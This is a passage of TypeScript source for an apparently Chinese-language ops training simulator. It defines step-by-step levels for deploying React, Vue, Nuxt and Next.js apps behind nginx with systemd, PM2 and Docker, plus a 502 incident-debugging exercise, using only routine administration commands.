    { id: "nginx-t", title: "校验配置", prompt: "老规矩：先 -t 再动线上。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx，走完整链路", prompt: "从 80 端口打 /healthz —— 请求经过 nginx → 8080 的 Go 二进制。返回 200 才算上线成功。", check: "走 80 端口访问 /healthz 返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/healthz", status: 200 } },
  ]},

  // ── 5. React SPA ──
  { id: 5, title: "React SPA：dist 交给 nginx", subtitle: "前端不用守护进程：构建出静态文件，nginx 直接发。但单页应用的路由是浏览器自己画的 —— 少了 try_files，用户在 /orders 一刷新就是 404。", difficulty: 3, icon: "◇", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "前端工程在 /srv/ops-console（React + Vite）。进到项目根目录。", check: "命令静默；pwd 显示 /srv/ops-console", hint: "cd /srv/ops-console", command: "cd /srv/ops-console", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-console" } },
    { id: "install", title: "按 lockfile 装依赖", prompt: "发布机上必须用 ci（照 package-lock 一模一样装），不能用 install —— 否则线上装出来的版本和测试过的不是同一套。", check: "终端出现 added ... packages，目录里出现 node_modules", hint: "npm ci", command: "npm ci", action: "npm-install", outcome: { kind: "dir", path: "/srv/ops-console/node_modules" } },
    { id: "build", title: "构建出 dist", prompt: "Vite 把 React 打包成静态文件，产物在 dist/：一个 index.html + assets/ 里的 js、css。", check: "终端出现 ✓ built in，并生成 dist/index.html", hint: "npm run build", command: "npm run build", action: "build", outcome: { kind: "file", path: "/srv/ops-console/dist/index.html" } },
    { id: "copy", title: "把产物放到 nginx 的站点目录", prompt: "nginx 不该直接读你的项目目录（部署时会被覆盖）。把 dist 整体拷到 /var/www/ 下面，nginx 只认那儿。", check: "/var/www/console/index.html 和 /var/www/console/assets/ 都在", hint: "sudo cp -r dist /var/www/console", command: "sudo cp -r dist /var/www/console", action: "cp", outcome: { kind: "all", of: [
      { kind: "file", path: "/var/www/console/index.html" },
      { kind: "dir", path: "/var/www/console/assets" },
    ] } },
    { id: "nginx-conf", title: "写静态站配置（关键在 try_files）", prompt: "用 sudo vim 新建 /etc/nginx/conf.d/ops-console.conf。重点是 try_files $uri /index.html —— 它让「磁盘上不存在的路径」全都交给 index.html，由前端路由自己渲染。少了这一行，用户刷新 /orders 就是 404。", check: "文件里出现 root /var/www/console; 和 try_files $uri /index.html;", hint: "sudo vim /etc/nginx/conf.d/ops-console.conf", command: "sudo vim /etc/nginx/conf.d/ops-console.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    root /var/www/console;",
      "    index index.html;",
      "",
      "    location / {",
      "        try_files $uri /index.html;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/nginx/conf.d/ops-console.conf", contains: "root /var/www/console;" },
      { kind: "file", path: "/etc/nginx/conf.d/ops-console.conf", contains: "try_files $uri /index.html;" },
    ] } },
    { id: "nginx-t", title: "校验配置", prompt: "老规矩：先 -t 再动线上。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx，首页和深链接都要通", prompt: "两个路径都要能开：/ 是首页，/orders 是前端路由的深链接（磁盘上根本没有这个目录，全靠 try_files 兜）。", check: "80 端口的 / 和 /orders 都返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "all", of: [
      { kind: "http", port: 80, path: "/", status: 200 },
      { kind: "http", port: 80, path: "/orders", status: 200 },
    ] } },
    { id: "verify-deep", title: "亲眼确认深链接返回的是页面", prompt: "再手工打一次 /orders：返回的必须是 index.html 的内容（里面有挂载点 div id=\"root\"），不是 nginx 的 404 页。", check: '输出里有 <div id="root">，说明是前端页面而不是 404', hint: "curl -s localhost/orders", command: "curl -s localhost/orders", action: "curl", outcome: { kind: "output", contains: 'id="root"' } },
  ]},

  // ── 6. Vue 子目录部署 ──
  { id: 6, title: "Vue 子目录部署：少一个斜杠的样子", subtitle: "后台要挂在 /admin/ 下面。这一步不只是改 nginx —— 前端构建时的 base 和 nginx 的 alias 必须对得上，差一个结尾斜杠，页面能开、资源全 404。", difficulty: 5, icon: "◫", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "后台前端在 /srv/ops-admin（Vue 3 + Vite）。进到项目根目录。", check: "命令静默；pwd 显示 /srv/ops-admin", hint: "cd /srv/ops-admin", command: "cd /srv/ops-admin", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-admin" } },
    { id: "install", title: "装依赖", prompt: "照 lockfile 装。", check: "目录里出现 node_modules", hint: "npm ci", command: "npm ci", action: "npm-install", outcome: { kind: "dir", path: "/srv/ops-admin/node_modules" } },
    { id: "build", title: "构建（注意资源前缀）", prompt: "vite.config.js 里写了 base: \"/admin/\" —— 因为这个后台不是挂在域名根上的。构建出来的 index.html 会去要 /admin/assets/…，构建日志里会专门提示这一行。", check: "dist/index.html 里引用的资源路径是 /admin/assets/…", hint: "npm run build", command: "npm run build", action: "build", outcome: { kind: "all", of: [
      { kind: "file", path: "/srv/ops-admin/dist/index.html" },
      { kind: "file", path: "/srv/ops-admin/dist/index.html", contains: "/admin/assets/" },
    ] } },
    { id: "copy", title: "把产物放到站点目录", prompt: "和上一个项目一样：dist 拷到 /var/www/ 下面。", check: "/var/www/admin/index.html 和 favicon.ico 都在", hint: "sudo cp -r dist /var/www/admin", command: "sudo cp -r dist /var/www/admin", action: "cp", outcome: { kind: "all", of: [
      { kind: "file", path: "/var/www/admin/index.html" },
      { kind: "file", path: "/var/www/admin/favicon.ico" },
    ] } },
    { id: "nginx-conf", title: "第一版配置：照最直接的想法写", prompt: "子目录部署用 alias（root 会把路径拼出 /admin/admin/…，是另一个坑）。用 sudo vim 新建 /etc/nginx/conf.d/admin.conf，先按右边这段敲 —— 注意这是「最直接的写法」，一会儿要亲手验它哪里不对。", check: "文件里有 location /admin/ 和 alias /var/www/admin;", hint: "sudo vim /etc/nginx/conf.d/admin.conf", command: "sudo vim /etc/nginx/conf.d/admin.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location /admin/ {",
      "        alias /var/www/admin;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/nginx/conf.d/admin.conf", contains: "location /admin/" },
      { kind: "file", path: "/etc/nginx/conf.d/admin.conf", contains: "alias /var/www/admin;" },
    ] } },
    { id: "nginx-t", title: "校验配置", prompt: "先说清楚：nginx -t 校验的是语法。语法没错、但路径拼出来是错的时候，-t 是发现不了的 —— 这正是线上事故的常见来源。", check: "终端出现 test is successful（语法没问题，不代表路径对）", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx，先看页面能不能开", prompt: "80 端口打 /admin/ —— 这一步是能开的（因为 index.html 正好落在 alias 指的那个目录上）。别急着说成功了，下一步看资源。", check: "80 端口的 /admin/ 返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/admin/", status: 200 } },
    { id: "probe-asset", title: "看静态资源到底能不能取到", prompt: "页面打开了，但白屏 —— 因为 js/css 全 404。挑一个静态资源请求看看：nginx 把 alias（结尾没有斜杠）直接拼上了剩下的路径，拼出来的路径根本不存在。（这一步只看现象，不挂判定）", check: "返回 404 Not Found —— 这就是「页面能开、一片白」的现场", hint: "curl -s localhost/admin/favicon.ico", command: "curl -s localhost/admin/favicon.ico", action: "curl" },
    { id: "fix-alias", title: "补上那个斜杠", prompt: "在 vim 里把这行改掉：这不是插入模式能干的活（插入只能往后加）。先按 : 进入命令模式，敲右边的替换命令 —— %s 是「整个文件」，把 alias 结尾补上斜杠，再 :wq 保存退出。", check: "文件里变成 alias /var/www/admin/;（结尾有斜杠）", hint: ":%s|/var/www/admin;|/var/www/admin/;| 然后 :wq", command: "sudo vim /etc/nginx/conf.d/admin.conf", action: "vim", vimSubstitute: ":%s|/var/www/admin;|/var/www/admin/;|", outcome: { kind: "file", path: "/etc/nginx/conf.d/admin.conf", contains: "alias /var/www/admin/;" } },
    { id: "reload", title: "热加载，验证资源有前缀的那个文件", prompt: "配置改对了，用 reload 热加载（不中断已有连接，生产上改配置就该这么干）。然后再打一次刚才 404 的那类静态资源 —— 这次必须 200，页面才真的能看。", check: "80 端口的 /admin/assets/index-xxz905h4.js 从 404 变成 200", hint: "sudo systemctl reload nginx", command: "sudo systemctl reload nginx", action: "systemctl", outcome: { kind: "http", port: 80, path: "/admin/assets/index-xxz905h4.js", status: 200 } },
  ]},

  // ── 7. Nuxt SSR ──
  { id: 7, title: "Nuxt SSR：node 起服务，nginx 反代", subtitle: "SSR 框架不是纯静态：HTML 是 node 进程现渲染的，但 _nuxt/ 里的资源是静态文件。一个端口、两个来源 —— 这一关练的就是把它拆对。", difficulty: 4, icon: "◨", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "博客站在 /srv/ops-blog（Nuxt 3）。进到项目根目录。", check: "命令静默；pwd 显示 /srv/ops-blog", hint: "cd /srv/ops-blog", command: "cd /srv/ops-blog", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-blog" } },
    { id: "install", title: "装依赖", prompt: "这个项目用的是 pnpm（package.json 里 nuxt 体积大，pnpm 装得快、磁盘也省）。", check: "终端出现 Done in ...，目录里出现 node_modules", hint: "pnpm install", command: "pnpm install", action: "npm-install", outcome: { kind: "dir", path: "/srv/ops-blog/node_modules" } },
    { id: "build", title: "构建出服务端产物", prompt: "Nuxt 构建出来的是「一个 node 服务」：.output/server/index.mjs 是入口，.output/public/ 是纯静态资源。", check: "生成 .output/server/index.mjs 和 .output/public/", hint: "pnpm build", command: "pnpm build", action: "build", outcome: { kind: "file", path: "/srv/ops-blog/.output/server/index.mjs" } },
    { id: "unit", title: "用 systemd 跑这个 node 服务", prompt: "用 sudo vim 新建 /etc/systemd/system/ops-blog.service：跑 node，入口是刚构建出来的 .output/server/index.mjs，端口用 Environment 传（代码读 $PORT）。", check: "文件里有 Environment=PORT=3000 和 ExecStart=/usr/bin/node .output/server/index.mjs", hint: "sudo vim /etc/systemd/system/ops-blog.service", command: "sudo vim /etc/systemd/system/ops-blog.service", action: "vim", vimAppend: [
      "[Unit]",
      "Description=Ops Blog (Nuxt SSR)",
      "After=network.target",
      "",
      "[Service]",
      "Type=simple",
      "User=deploy",
      "WorkingDirectory=/srv/ops-blog",
      "Environment=PORT=3000",
      "ExecStart=/usr/bin/node .output/server/index.mjs",
      "Restart=on-failure",
      "",
      "[Install]",
      "WantedBy=multi-user.target",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/systemd/system/ops-blog.service", contains: "Environment=PORT=3000" },
      { kind: "file", path: "/etc/systemd/system/ops-blog.service", contains: "ExecStart=/usr/bin/node .output/server/index.mjs" },
    ] } },
    { id: "reload", title: "让 systemd 认识新单元", prompt: "老规矩：新写 unit 先 daemon-reload。", check: "命令静默", hint: "sudo systemctl daemon-reload", command: "sudo systemctl daemon-reload", action: "systemctl" },
    { id: "start", title: "起 node 服务", prompt: "起来之后 node 会听在 3000 上。先直连确认服务本身是活的。", check: "命令静默；ss -lntp 里 3000 上有 node 在听", hint: "sudo systemctl enable --now ops-blog", command: "sudo systemctl enable --now ops-blog", action: "systemctl", outcome: { kind: "listener", port: 3000 } },
    { id: "copy-assets", title: "把静态资源也交给 nginx", prompt: "SSR 也可以优化：HTML 让 node 渲染，但 /_nuxt/ 那些 js/css 让 nginx 直接发文件，省掉一次 node 转发。把 .output/public 拷到站点目录。", check: "/var/www/ops-blog/index.html 和 _nuxt/ 目录都在", hint: "sudo cp -r .output/public /var/www/ops-blog", command: "sudo cp -r .output/public /var/www/ops-blog", action: "cp", outcome: { kind: "all", of: [
      { kind: "file", path: "/var/www/ops-blog/index.html" },
      { kind: "dir", path: "/var/www/ops-blog/_nuxt" },
    ] } },
    { id: "nginx-conf", title: "一个入口，两条来源", prompt: "用 sudo vim 新建 /etc/nginx/conf.d/ops-blog.conf：/_nuxt/ 走 alias 直接发文件，其余全部 proxy_pass 给 3000 的 node。注意 location 的长短匹配 —— /_nuxt/ 更长，优先命中。", check: "文件里同时有 alias …/_nuxt/ 和 proxy_pass http://127.0.0.1:3000;", hint: "sudo vim /etc/nginx/conf.d/ops-blog.conf", command: "sudo vim /etc/nginx/conf.d/ops-blog.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location /_nuxt/ {",
      "        alias /var/www/ops-blog/_nuxt/;",
      "    }",
      "",
      "    location / {",
      "        proxy_pass http://127.0.0.1:3000;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/nginx/conf.d/ops-blog.conf", contains: "alias /var/www/ops-blog/_nuxt/;" },
      { kind: "file", path: "/etc/nginx/conf.d/ops-blog.conf", contains: "proxy_pass http://127.0.0.1:3000;" },
    ] } },
    { id: "nginx-t", title: "校验配置", prompt: "老规矩：先 -t 再动线上。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx：HTML 和静态资源都要通", prompt: "两条路都要验：/ 是 node 渲染出来的 HTML，/_nuxt/entry.xxmvc2v4.js 是 nginx 直接发的静态文件。一条不通，用户那边就是半残的页面。", check: "80 端口的 / 和 /_nuxt/entry.xxmvc2v4.js 都返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "all", of: [
      { kind: "http", port: 80, path: "/", status: 200 },
      { kind: "http", port: 80, path: "/_nuxt/entry.xxmvc2v4.js", status: 200 },
    ] } },
    { id: "verify", title: "看服务的最终状态", prompt: "最后确认一次守护进程自己的说法：systemd 认为它在跑，且带着日志。", check: "输出里有 Active: active (running)", hint: "systemctl status ops-blog", command: "systemctl status ops-blog", action: "service-status", outcome: { kind: "output", contains: "active (running)" } },
  ]},

  // ── 8. Next standalone + PM2 + Docker ──
  { id: 8, title: "Next standalone + PM2 + Docker", subtitle: "三种交付形态一次走完：standalone 产物必须手动补 static 和 public（忘了就是白屏），PM2 管进程并落盘，最后再打成容器从另一个端口发一遍。", difficulty: 5, icon: "◧", steps: [
    { id: "cd", title: "站到项目目录里", prompt: "门户站前端在 /srv/ops-web（Next.js，next.config 里开了 output: \"standalone\"）。进到项目根目录。", check: "命令静默；pwd 显示 /srv/ops-web", hint: "cd /srv/ops-web", command: "cd /srv/ops-web", action: "cd", outcome: { kind: "cwd", path: "/srv/ops-web" } },
    { id: "install", title: "装依赖", prompt: "照 lockfile 装。", check: "目录里出现 node_modules", hint: "npm ci", command: "npm ci", action: "npm-install", outcome: { kind: "dir", path: "/srv/ops-web/node_modules" } },
    { id: "build", title: "构建出 standalone 产物", prompt: "构建完看 .next/ 下面：standalone/ 里是「只够跑起来」的最小副本（server.js + 服务端代码），但它**不含** static 和 public —— 这是 next build 的正常行为，不是 bug。", check: "生成 .next/standalone/server.js", hint: "npm run build", command: "npm run build", action: "build", outcome: { kind: "file", path: "/srv/ops-web/.next/standalone/server.js" } },
    { id: "copy-static", title: "补上 static（忘了就是白屏）", prompt: "standalone 目录里没有 .next/static，而浏览器要的 js/css 全在那儿。把它拷进 standalone 里 —— 线上白屏十次有八次是漏了这一步。", check: ".next/standalone/.next/static/chunks 出现", hint: "cp -r .next/static .next/standalone/.next/static", command: "cp -r .next/static .next/standalone/.next/static", action: "cp", outcome: { kind: "dir", path: "/srv/ops-web/.next/standalone/.next/static/chunks" } },
    { id: "copy-public", title: "补上 public", prompt: "public/ 里的东西（robots.txt、logo 之类）同样不在 standalone 副本里，一起拷过去。", check: ".next/standalone/public 出现", hint: "cp -r public .next/standalone/public", command: "cp -r public .next/standalone/public", action: "cp", outcome: { kind: "dir", path: "/srv/ops-web/.next/standalone/public" } },
    { id: "pm2-start", title: "用 PM2 把 node 进程管起来", prompt: "这一台机器上不止一个 node 服务，PM2 负责看住它们。从项目根目录按相对路径启动 standalone 的入口，并给它一个名字。", check: "pm2 list 表格里 ops-web 是 online；ss -lntp 里 3000 上有 node", hint: "pm2 start .next/standalone/server.js --name ops-web", command: "pm2 start .next/standalone/server.js --name ops-web", action: "pm2-start", outcome: { kind: "listener", port: 3000 } },
    { id: "pm2-save", title: "把进程列表存下来", prompt: "PM2 自己记的进程列表默认只在内存里，机器重启就没了。pm2 save 把它落到 ~/.pm2/dump.pm2 —— 这是「重启后服务还在」的关键一步。", check: "终端出现 Successfully saved in /home/deploy/.pm2/dump.pm2", hint: "pm2 save", command: "pm2 save", action: "pm2-save", outcome: { kind: "file", path: "/home/deploy/.pm2/dump.pm2" } },
    { id: "nginx-conf", title: "静态资源交给 nginx，HTML 交给 node", prompt: "用 sudo vim 新建 /etc/nginx/conf.d/ops-web.conf：/_next/static/ 让 nginx 直接从 standalone 目录里发文件，其余转给 3000 的 node。", check: "文件里同时有 alias /srv/ops-web/.next/standalone/.next/static/; 和 proxy_pass http://127.0.0.1:3000;", hint: "sudo vim /etc/nginx/conf.d/ops-web.conf", command: "sudo vim /etc/nginx/conf.d/ops-web.conf", action: "vim", vimAppend: [
      "server {",
      "    listen 80;",
      "    server_name _;",
      "",
      "    location /_next/static/ {",
      "        alias /srv/ops-web/.next/standalone/.next/static/;",
      "    }",
      "",
      "    location / {",
      "        proxy_pass http://127.0.0.1:3000;",
      "    }",
      "}",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/etc/nginx/conf.d/ops-web.conf", contains: "alias /srv/ops-web/.next/standalone/.next/static/;" },
      { kind: "file", path: "/etc/nginx/conf.d/ops-web.conf", contains: "proxy_pass http://127.0.0.1:3000;" },
    ] } },
    { id: "nginx-t", title: "校验配置", prompt: "老规矩：先 -t 再动线上。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "nginx-start", title: "起 nginx：页面和静态资源都要通", prompt: "/ 由 node 渲染，/_next/static/chunks/main-app-xxctbklo.js 由 nginx 直接发 —— 少了第 4 步那次拷贝，这条就是 404。", check: "80 端口的 / 和 /_next/static/chunks/main-app-xxctbklo.js 都返回 200", hint: "sudo systemctl start nginx", command: "sudo systemctl start nginx", action: "systemctl", outcome: { kind: "all", of: [
      { kind: "http", port: 80, path: "/", status: 200 },
      { kind: "http", port: 80, path: "/_next/static/chunks/main-app-xxctbklo.js", status: 200 },
    ] } },
    { id: "docker-build", title: "打成镜像，用另一种方式交付", prompt: "同一份产物还能装进容器发。项目里有 Dockerfile（把 standalone / static / public 拷进镜像）。用当前目录当构建上下文构建，打上版本标签。", check: "终端出现 naming to docker.io/library/ops-web:1.0", hint: "docker build -t ops-web:1.0 .", command: "docker build -t ops-web:1.0 .", action: "docker-build", outcome: { kind: "output", contains: "naming to docker.io/library/ops-web:1.0" } },
    { id: "docker-run", title: "跑起来：容器内 3000，宿主机 8080", prompt: "容器里服务还是听 3000，用 -p 8080:3000 把它映射到宿主机的 8080 —— 这样它和宿主机的 3000 互不打架。", check: "ss -lntp 里 8080 上出现 docker-proxy；80 之外再开一个交付通道", hint: "docker run -d -p 8080:3000 --name ops-web-docker ops-web:1.0", command: "docker run -d -p 8080:3000 --name ops-web-docker ops-web:1.0", action: "docker-run", outcome: { kind: "all", of: [
      { kind: "listener", port: 8080 },
      { kind: "http", port: 8080, path: "/", status: 200 },
    ] } },
    { id: "verify-docker", title: "验证容器那条通道", prompt: "直接从宿主机 8080 打容器里的服务，确认这条交付通道真的通。", check: "输出里有 It works!（容器回的那一页）", hint: "curl -s localhost:8080/", command: "curl -s localhost:8080/", action: "curl", outcome: { kind: "output", contains: "It works!" } },
  ]},

  // ── 9. 502 事故排查 ──
  { id: 9, title: "🚨 发布事故：502 Bad Gateway", subtitle: "昨晚发完版，门户从 80 进来全是 502。nginx 说配置没错，应用进程也在 —— 两个都对的东西拼在一起为什么是坏的？找出根因，修好，然后写下复盘。", difficulty: 5, icon: "⚡", steps: [
    { id: "symptom", title: "第一步：确认现象", prompt: "事故处理第一件事不是改东西，是确认「坏成什么样」。只看响应头，看一眼状态码和 Server 字段。（这一步只看现象、不挂判定：修好之后这里就是 200 了）", check: "回一行 HTTP/1.1 502 Bad Gateway —— 说明门开了、后面没人接", hint: "curl -s -I localhost/", command: "curl -s -I localhost/", action: "curl" },
    { id: "nginx-t", title: "第二步：排除「配置写错了」", prompt: "502 先想到 nginx 配置坏。但 -t 说语法是好的 —— 语法对不等于路径对，这条线索把方向逼向内层。", check: "终端出现 test is successful", hint: "sudo nginx -t", command: "sudo nginx -t", action: "nginx", outcome: { kind: "output", contains: "test is successful" } },
    { id: "error-log", title: "第三步：读 nginx 的错误日志", prompt: "语法没错，那就问 nginx 自己：它到底连谁失败了。error.log 里写着最直接的那一句。", check: "输出里有 connect() failed (111: Connection refused) while connecting to upstream", hint: "sudo tail -n 20 /var/log/nginx/error.log", command: "sudo tail -n 20 /var/log/nginx/error.log", action: "tail", outcome: { kind: "output", contains: "connect() failed" } },
    { id: "ss", title: "第四步：看上游端口上有没有人", prompt: "日志说是「连不上上游」。那就看端口表：nginx 配的上游端口是空的，应用跑去别的端口上听去了 —— 这就是 502 的直接原因。（这一步只看现象、不挂判定）", check: "8081 上有 java 在听，8080 上什么都没有", hint: "ss -lntp", command: "ss -lntp", action: "ss" },
    { id: "journal", title: "第五步：让应用自己说它听了哪个端口", prompt: "应用日志里写着它启动时用的端口。这一条把「谁改错了」钉在应用侧。", check: "输出里有 Tomcat initialized with port(s): 8081 (http)", hint: "sudo journalctl -u ops-api -n 30", command: "sudo journalctl -u ops-api -n 30", action: "journalctl", outcome: { kind: "output", contains: "port(s): 8081" } },
    { id: "read-config", title: "第六步：找到改错的那个人", prompt: "应用听 8081 是它自己配置里写的。把配置文件读一遍，确认端口真的被改过。（这一步只看现象、不挂判定）", check: "application.yml 里 server.port 是 8081，而 nginx 的上游还是 8080", hint: "cat /srv/ops-api/src/main/resources/application.yml", command: "cat /srv/ops-api/src/main/resources/application.yml", action: "cat" },
    { id: "fix-config", title: "第七步：改回去（但不重启）", prompt: "根因确认：配置文件被改过，nginx 上游没跟着改。用 sudo vim 打开 application.yml，在命令模式里敲右边的替换命令（插入模式只能往后加，改存量内容必须用 :s），把 8081 改回 8080，然后 :wq。注意：改文件不会影响已经在跑的进程 —— 端口是进程起来那一刻定下来的。", check: "文件里 server.port 变回 8080", hint: ":%s/port: 8081/port: 8080/ 然后 :wq", command: "sudo vim /srv/ops-api/src/main/resources/application.yml", action: "vim", vimSubstitute: ":%s/port: 8081/port: 8080/", outcome: { kind: "file", path: "/srv/ops-api/src/main/resources/application.yml", contains: "port: 8080" } },
    { id: "restart", title: "第八步：重启让新端口生效", prompt: "配置文件改完必须重启进程才读得到。重启后应用听 8080 —— 和 nginx 的上游一致了，链路就通了。", check: "ss -lntp 里 8080 上有 java；80 端口的 / 返回 200（不再是 502）", hint: "sudo systemctl restart ops-api", command: "sudo systemctl restart ops-api", action: "systemctl", outcome: { kind: "all", of: [
      { kind: "listener", port: 8080 },
      { kind: "http", port: 80, path: "/", status: 200 },
    ] } },
    { id: "health", title: "第九步：从外部验一次真实的健康检查", prompt: "别只看状态码。走 80 端口打一次业务健康检查，确认返回的是应用真实的应答，不是 nginx 的兜底页。", check: '走 80 端口访问 /actuator/health 回 {"status":"UP"}', hint: "curl -s localhost/actuator/health", command: "curl -s localhost/actuator/health", action: "curl", outcome: { kind: "output", contains: '"status":"UP"' } },
    { id: "enable", title: "第十步：别再让重启重演一次", prompt: "复盘时发现：这个服务是靠人工 start 起来的，从来没 enable 过 —— 机器一重启它就没了。顺手把开机自启设上（它已经在跑，不用 --now）。", check: "systemctl is-enabled ops-api 回 enabled（/etc/systemd/system/multi-user.target.wants/ 下有了链接）", hint: "sudo systemctl enable ops-api", command: "sudo systemctl enable ops-api", action: "systemctl", outcome: { kind: "symlink", path: "/etc/systemd/system/multi-user.target.wants/ops-api.service", target: "/etc/systemd/system/ops-api.service" } },
    { id: "postmortem", title: "第十一步：写下复盘", prompt: "事故处理完必须留记录，否则下次还会犯。用 vim 新建 /home/deploy/postmortem.txt，按右边这几行敲进去（英文写，格式就是「现象 / 根因 / 处置 / 预防」）。", check: "文件里同时写了 8081（改错的值）和 8080（改回的值）", hint: "vim /home/deploy/postmortem.txt", command: "vim /home/deploy/postmortem.txt", action: "vim", vimAppend: [
      "Incident: portal returned 502 for every request after the release.",
      "Root cause: src/main/resources/application.yml had server.port changed to 8081",
      "while the nginx upstream in /etc/nginx/conf.d/ops-api.conf still pointed at 8080.",
      "Fix: changed the port back to 8080 and restarted ops-api.service.",
      "Prevention: always curl the health endpoint through nginx right after a release,",
      "and enable every new unit so a reboot cannot bring the service down again.",
    ].join("\n"), outcome: { kind: "all", of: [
      { kind: "file", path: "/home/deploy/postmortem.txt", contains: "8081" },
      { kind: "file", path: "/home/deploy/postmortem.txt", contains: "8080" },
    ] } },
    { id: "verify", title: "第十二步：收尾确认", prompt: "最后看一眼端口表：80 上 nginx 在接客，8080 上是应用本尊，8081 上已经没人了。这就是「修好了」的样子。", check: "ss -lntp 里 80 和 8080 都在听，8081 已经空出来", hint: "ss -lntp", command: "ss -lntp", action: "ss", outcome: { kind: "output", contains: [":80", ":8080"], notContains: ":8081" } },
  ]},
];

export const levelsByPlatform: Record<PlatformId, ChallengeLevel[]> = {
  linux: linuxLevels,
  git: gitLevels,
  windows: windowsLevels,
  docker: dockerLevels,
  deploy: deployLevels,
};

/**
 * 展示/推进顺序 ≠ 判定顺序：关卡 id 与判定一字不动，只是「小题在前、大题压轴」。
 * linux 的剧情大题（30-42：终极考核、深夜拯救、取证、终局……）排在基础题与短参数专项后面；
 * 其它平台本来就是由浅入深排的，原序返回。
 * 大厅列表和「下一关」的推进都走这份顺序；进度存档按 level id 存，不受影响。
 */
const LINUX_DISPLAY_ORDER: number[] = [
  ...Array.from({ length: 29 }, (_, i) => i + 1),          // 1-29 基础小题
  ...Array.from({ length: 24 }, (_, i) => i + 43),         // 43-66 短参数/配置格式小关
  ...Array.from({ length: 13 }, (_, i) => i + 30),         // 30-42 剧情大题压轴
];

export function orderedLevels(platform: PlatformId): ChallengeLevel[] {
  const levels = levelsByPlatform[platform];
  if (platform !== "linux") return levels;
  const byId = new Map(levels.map((level) => [level.id, level]));
  const ordered = LINUX_DISPLAY_ORDER.map((id) => byId.get(id)).filter((level): level is ChallengeLevel => Boolean(level));
  // 防御：万一将来加关忘了同步顺序表，落下的关卡补在末尾，绝不能悄悄消失
  const seen = new Set(ordered.map((level) => level.id));
  return [...ordered, ...levels.filter((level) => !seen.has(level.id))];
}

// ─── State Factory ───────────────────────────────────────────

const baseFiles = {
  "README.md": "# ops-lab\n运维训练中心项目",
  "app.js": "console.log('ops lab');",
  "config.yml": "env: training\nport: 8080",
};

export function createInitialState(platform: PlatformId): ShellState {
  const state: ShellState = {
    platform,
    cwd: platform === "windows" ? "C:\\OpsLab\\Training" : platform === "git" ? "~/project" : platform === "linux" ? "/home/student" : "~",
    user: platform === "windows" ? "Student" : platform === "docker" ? "docker" : platform === "git" ? "git-student" : "student",
    files: { ...baseFiles, "deploy.sh": "#!/bin/bash\necho deploy", "notes.txt": "运维交接记录\n状态：待处理" },
    staged: [],
    commits: [],
    branches: { main: null },
    branch: "main",
    remote: null,
    images: {},
    containers: {},
    services: { nginx: "Stopped", W32Time: "Stopped", sshd: "Running" },
    volumes: [],
    networks: ["bridge", "host", "none"],
    modified: [],
  };
  if (platform === "git") {
    state.gitConfig = { "user.name": "Student", "user.email": "student@ops-lab.local", "core.editor": "vim", "color.ui": "auto" };
    state.submodules = {};
    state.tags = {};
    state.worktrees = { "~/project": "main" };
    state.bisect = null;
    state.conflict = null;
  }
  if (platform === "windows") {
    // 教学日志文件：Get-Content / Select-String / Export-Csv 都读它，学生能对照着看
    state.files["Logs/app.log"] = "2026-09-10 10:14:02 Info: service started\n2026-09-10 10:15:33 Error: failed to connect to database\n2026-09-10 10:18:47 Warning: response time above 2s\n2026-09-10 10:21:04 Error: retry limit reached\n";
    state.files["Logs/system.log"] = "2026-09-10 10:20:12 Error: disk space is low on volume C:\n2026-09-10 10:22:30 Info: scheduled task BackupTask started\n";
    state.files["readme.txt"] = "Windows operations training log\nStatus: Ready\n";
    // wuauserv 故意是停的：终极考核第一件事就是找出「哪个服务停了」
    state.services = { ...state.services, wuauserv: "Stopped" };
  }
  if (platform === "docker") {
    state.compose = null;
  }
  if (platform === "linux") {
    state.linuxFs = buildInitialTree();
    state.users = { ...DEFAULT_USERS };
    state.groups = { ...DEFAULT_GROUPS };
    state.currentUser = "student";
    state.originalUser = "student";
    state.suStack = [];
    state.pendingAuth = null;
    state.mounts = { ...DEFAULT_MOUNTS };
    state.devices = {};
    state.env = { ...DEFAULT_ENV };
    state.cwd = "/home/student";
    state.prevCwd = "/home/student";
    state.exitCode = 0;
    // 公共教学机上防火墙装着但没开（真机 Ubuntu 装完 ufw 默认就是 inactive）
    state.firewall = { enabled: false, defaultIncoming: "allow", defaultOutgoing: "allow", rules: [] };
    state.listeners = defaultListeners();
  }
  if (platform === "deploy") {
    /* 部署实战：这台机器就是一台真正的应用服务器，所以底座和 Linux 完全一样
